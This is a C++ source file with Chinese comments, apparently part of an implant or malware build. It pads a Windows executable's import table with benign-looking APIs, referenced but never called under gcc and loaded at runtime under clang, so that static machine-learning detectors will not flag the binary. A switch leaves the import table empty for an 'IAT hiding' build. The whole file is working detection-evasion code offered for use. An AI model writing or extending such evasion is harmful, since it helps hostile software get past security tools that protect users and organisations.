// ============================================================================
// bloat.cpp —— IAT 伪装 / 模块面伪装（只对"非 IAT Hiding"的构建生效）
//
// 目的：单 EXE 形态若导入表只有 KERNEL32+msvcrt，静态 ML 会当成异常特征。
//
// 两条实现路径（踩坑后的分叉）：
//   gcc    —— 静态导入一组"正常程序也会用"的 API（只取地址、不调用），
//             PE 导入表因此看起来像普通 GUI/服务程序；
//   clang  —— 交叉 clang(--target=mingw) 不像 gcc 驱动那样自动带上 mingw 导入库，
//             静态导入会在 Linux 上链接失败（undefined reference to MessageBoxA）。
//             所以 clang 构建改为**运行时加载**：LoadLibraryA 把同样的 DLL 拉进进程，
//             再按名字取几个导出 —— 模块列表/加载行为一致，且无任何链接期依赖。
//
// 编译加 -DIAT_HIDING 时整份为空（该构建本来就要空导入表）。
// ============================================================================

#include <windows.h>

#ifndef IAT_HIDING

extern "C" ULONG_PTR BloatTouch(ULONG index);

#if !defined(__clang__)

/* ---- gcc / mingw：静态导入（PE 导入表更"正常"） ---- */
__attribute__((used)) static void* const g_benign_imports[] = {
	(void*)&MessageBoxA,
	(void*)&GetSystemMetrics,
	(void*)&GetForegroundWindow,
	(void*)&GetDC,
	(void*)&ReleaseDC,
	(void*)&ShellExecuteA,
	(void*)&GetModuleFileNameA,
	(void*)&RegQueryValueExA,
	(void*)&RegCloseKey,
	(void*)&GetUserNameA,
	(void*)&GetComputerNameA,
	(void*)&GetTickCount64,
	(void*)&QueryPerformanceCounter,
	(void*)&GetSystemTimeAsFileTime,
	(void*)&WideCharToMultiByte,
	(void*)&MultiByteToWideChar,
	(void*)&GetVersionExA,
	(void*)&IsDebuggerPresent,
};

__attribute__((used)) extern "C" ULONG_PTR BloatTouch(ULONG index)
{
	if (index >= sizeof(g_benign_imports) / sizeof(g_benign_imports[0]))
		return 0;
	return (ULONG_PTR)g_benign_imports[index];
}

#else   /* __clang__ */

/* ---- clang：运行时加载同样的模块，零链接期依赖 ---- */
__attribute__((used)) extern "C" ULONG_PTR BloatTouch(ULONG index)
{
	static ULONG_PTR s_hits = 0;
	if (s_hits)
		return s_hits;

	static const char* dlls[] = {
		"user32.dll", "shell32.dll", "advapi32.dll", "gdi32.dll",
	};
	static const char* fns[] = {
		"MessageBoxA", "ShellExecuteA", "RegQueryValueExA", "GetDC",
	};

	for (int i = 0; i < 4; i++) {
		HMODULE h = LoadLibraryA(dlls[i]);
		if (h && GetProcAddress(h, fns[i]))
			s_hits++;
	}
	(void)index;
	return s_hits;
}

#endif  /* __clang__ */

#else   /* IAT_HIDING */

extern "C" ULONG_PTR BloatTouch(ULONG index) { (void)index; return 0; }

#endif  /* IAT_HIDING */
